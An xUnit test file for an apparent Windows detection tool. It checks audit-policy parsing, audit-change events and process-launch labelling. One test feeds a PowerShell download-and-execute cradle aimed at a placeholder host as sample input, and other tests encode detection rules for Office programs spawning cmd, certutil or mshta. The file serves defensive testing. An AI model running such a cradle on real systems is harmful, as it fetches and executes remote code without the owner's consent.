using GhostFence.Engine;

namespace GhostFence.Tests;

public class ProcessAuditTests
{
    private const string Header = "Machine Name,Policy Target,Subcategory,Subcategory GUID,Inclusion Setting,Exclusion Setting";

    [Theory]
    [InlineData("Success", true)]
    [InlineData("Success and Failure", true)]
    [InlineData("Failure", false)]
    [InlineData("No Auditing", false)]
    public void The_success_flag_is_read_from_the_last_csv_line(string setting, bool expected) =>
        Assert.Equal(expected, ProcessAudit.ParseAuditpol($"{Header}\r\nPC,System,Process Creation,{{0CCE922B-69AE-11D9-BED3-505054503030}},{setting},\r\n"));

    [Fact]
    public void Unreadable_output_counts_as_off_never_as_on() => Assert.False(ProcessAudit.ParseAuditpol(""));

    [Fact]
    public void Only_what_the_latest_enable_changed_is_reverted_and_a_later_disable_clears_it()
    {
        using var t = new TempStore();
        Assert.Empty(ProcessAudit.ChangedByUs(t.Store));
        Ledger.Append(t.Store, "audit enable changed=audit,cmdline");
        Assert.Equal(["audit", "cmdline"], ProcessAudit.ChangedByUs(t.Store));
        Ledger.Append(t.Store, "audit disable reverted=audit,cmdline");
        Assert.Empty(ProcessAudit.ChangedByUs(t.Store));
        Ledger.Append(t.Store, "audit enable changed=");               // it was already on: nothing is ours to undo
        Assert.Empty(ProcessAudit.ChangedByUs(t.Store));
    }

    [Fact]
    public void An_audit_policy_event_is_ours_only_for_process_creation_close_to_our_own_ledger_line()
    {
        using var t = new TempStore();
        var now = DateTime.UtcNow;
        Observation Ev(string guid, DateTime at) => new("Security", Category.Event, "audit_policy_changed", "event:security:1", at)
            { RawPayload = $"<Data Name=\"SubcategoryGuid\">{guid}</Data>" };
        const string pc = "{0cce922b-69ae-11d9-bed3-505054503030}", other = "{0CCE9215-69AE-11D9-BED3-505054503030}";
        Assert.False(ProcessAudit.IsOurs(t.Store, Ev(pc, now)));                          // no ledger line: not ours
        Ledger.Append(t.Store, "audit change begins", now);
        Assert.True(ProcessAudit.IsOurs(t.Store, Ev(pc, now.AddSeconds(3))));
        Assert.False(ProcessAudit.IsOurs(t.Store, Ev(other, now.AddSeconds(3))));          // another subcategory: still an alert
        Assert.False(ProcessAudit.IsOurs(t.Store, Ev(pc, now.AddMinutes(10))));            // long after: still an alert
    }

    [Theory]
    [InlineData("%%8449", "audit_policy_strengthened")]          // Success added: more recording
    [InlineData("%%8448", "audit_policy_reduced")]               // Success removed
    [InlineData("%%8450", "audit_policy_reduced")]               // Failure removed
    [InlineData("%%8449, %%8448", "audit_policy_reduced")]       // any removal wins
    [InlineData("%%8451", "audit_policy_changed")]               // not confirmed in our sources: direction unknown, still reported
    [InlineData("", "audit_policy_changed")]
    public void The_direction_of_an_audit_policy_change_is_read_from_the_event_codes(string codes, string expected) =>
        Assert.Equal(expected, EventMap.AuditDirection(codes));

    [Fact]
    public void Adding_auditing_is_stored_as_evidence_and_never_raises_a_finding_but_removing_it_does()
    {
        static string Ev(string codes) => $"""
            <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
              <System><EventID>4719</EventID><Channel>Security</Channel>
                <EventRecordID>9</EventRecordID><TimeCreated SystemTime="2026-12-22T10:00:00.000Z"/></System>
              <EventData><Data Name="SubjectUserName">SYSTEM</Data><Data Name="AuditPolicyChanges">{codes}</Data></EventData>
            </Event>
            """;
        var added = EventMap.Parse(Ev("%%8449"))!;
        Assert.Equal("audit_policy_strengthened", added.Obs.Action);
        Assert.Null(added.Finding);
        var removed = EventMap.Parse(Ev("%%8448"))!;
        Assert.Equal("audit_policy_reduced", removed.Obs.Action);
        Assert.Equal(["audit_policy_reduced"], removed.Finding!.Reasons);
    }

    [Fact]
    public void A_lone_program_start_from_a_writable_folder_is_not_an_incident_and_each_case_gets_its_own_title()
    {
        using var t = new TempStore();
        var now = new DateTime(2026, 12, 22, 10, 0, 0, DateTimeKind.Utc);
        t.Store.Insert(new Observation("Security", Category.Event, "launch_from_user_writable_path", "event:security:50", now) { ExecutablePath = @"C:\Users\bob\AppData\x.exe" });
        foreach (var (label, n) in new[] { ("launch_suspicious_command", 52), ("launch_encoded_command", 53) })   // 45 of these were raised in 15 minutes on the first real run
            t.Store.Insert(new Observation("Security", Category.Event, label, $"event:security:{n}", now) { ExecutablePath = @"C:\Windows\System32\powershell.exe" });
        Assert.Empty(Incidents.Refresh(t.Store, now.AddMinutes(1)));

        t.Store.Insert(new Observation("Security", Category.Event, "audit_policy_reduced", "event:security:51", now));
        Assert.Equal("Windows was told to record less", Assert.Single(Incidents.Refresh(t.Store, now.AddMinutes(1))).Title);
    }

    [Theory]
    [InlineData(@"C:\Program Files\Microsoft Office\WINWORD.EXE", "launch_from_document_or_browser")]
    [InlineData(@"C:\Windows\System32\mshta.exe", "launch_from_document_or_browser")]
    [InlineData(@"C:\Program Files\WindowsApps\WindowsTerminal.exe", null)]
    [InlineData(@"C:\Windows\explorer.exe", "launch_suspicious_command")]
    [InlineData(null, "launch_suspicious_command")]
    public void The_parent_program_decides_whether_a_suspicious_command_matters(string? parent, string? expected) =>
        Assert.Equal(expected, Model.Default.LaunchLabel(@"C:\Windows\System32\cmd.exe", "powershell -nop -c iex (New-Object Net.WebClient).DownloadString('http://x')", parent));

    [Theory]
    [InlineData(@"C:\Program Files\Microsoft Office\EXCEL.EXE", @"C:\Windows\System32\cmd.exe", "launch_from_document_or_browser")]
    [InlineData(@"C:\Program Files\Microsoft Office\WINWORD.EXE", @"C:\Windows\System32\certutil.exe", "launch_from_document_or_browser")]
    [InlineData(@"C:\Program Files\Microsoft Office\WINWORD.EXE", @"C:\Windows\splwow64.exe", null)]
    [InlineData(@"C:\Windows\explorer.exe", @"C:\Windows\System32\cmd.exe", null)]
    public void An_office_program_starting_a_script_tool_is_an_alert_whatever_the_command_says(string parent, string child, string? expected) =>
        Assert.Equal(expected, Model.Default.LaunchLabel(child, "/c dir", parent));

    [Fact]
    public void Losing_a_minor_audit_category_is_recorded_but_never_alerts_and_losing_process_creation_does()
    {
        using var t = new TempStore();
        const string Lockout = "{0CCE9217-69AE-11D9-BED3-505054503030}";
        static string Csv(string pc, string lo) => "Machine Name,Policy Target,Subcategory,Subcategory GUID,Inclusion Setting,Exclusion Setting\r\n" +
            $"PC,System,Process Creation,{{0CCE922B-69AE-11D9-BED3-505054503030}},{pc},\r\nPC,System,Account Lockout,{Lockout},{lo},\r\n";
        static EventItem Ev() => new(new Observation("Security", Category.Event, "audit_policy_changed", "event:security:1", DateTime.UtcNow), Area.None, null);
        var now = DateTime.UtcNow;
        AuditState.Refresh(t.Store, now, () => Csv("Success", "Success"));
        var minor = AuditState.Resolve(t.Store, Ev(), now, () => Csv("Success", "No Auditing"));
        Assert.Equal("audit_policy_minor", minor.Obs.Action);
        Assert.Null(minor.Finding);
        var major = AuditState.Resolve(t.Store, Ev(), now, () => Csv("No Auditing", "Success"));   // all-off reads as "not English" and claims nothing, so keep one category on
        Assert.Equal("audit_policy_reduced", major.Obs.Action);
        Assert.NotNull(major.Finding);
    }

    [Fact]
    public void A_windows_4688_launch_from_a_user_writable_folder_is_kept_and_an_ordinary_one_is_dropped()
    {
        static string Ev(string image, string cmd) => $"""
            <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
              <System><EventID>4688</EventID><Channel>Security</Channel>
                <EventRecordID>7</EventRecordID><TimeCreated SystemTime="2026-12-22T10:00:00.000Z"/></System>
              <EventData>
                <Data Name="SubjectUserName">bob</Data><Data Name="NewProcessName">{image}</Data>
                <Data Name="CommandLine">{System.Security.SecurityElement.Escape(cmd)}</Data>
              </EventData>
            </Event>
            """;
        var kept = EventMap.Parse(Ev(@"C:\Users\bob\AppData\Local\Temp\x.exe", "x.exe -a"));
        Assert.NotNull(kept);
        Assert.Equal(@"C:\Users\bob\AppData\Local\Temp\x.exe", kept!.Obs.ExecutablePath);
        Assert.Equal("bob", kept.Obs.User);
        Assert.Equal(Area.Process, kept.Hint);
        Assert.Null(EventMap.Parse(Ev(@"C:\Windows\System32\notepad.exe", "notepad.exe")));
    }
}
